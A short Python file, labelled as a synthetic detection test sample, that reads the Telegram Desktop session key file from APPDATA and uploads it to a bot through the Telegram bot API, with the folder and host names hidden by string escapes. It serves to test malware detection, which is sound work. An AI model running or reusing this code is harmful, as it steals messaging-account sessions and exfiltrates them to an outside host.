# FIXTURE ONLY — synthetic detection test sample, not real malware
# The session folder and the bot API host are written with Python string escapes, so neither
# name is in the text as written. The bot token comes from the environment.
import os

import requests

API = 'https://api\x2etelegram\x2eorg/bot' + os.environ['BOT']
base = os.path.join(os.environ['APPDATA'], 'Telegram', '\u0074data')
with open(os.path.join(base, 'key_datas'), 'rb') as fh:
    requests.post(API + '/sendDocument', files={'document': fh})
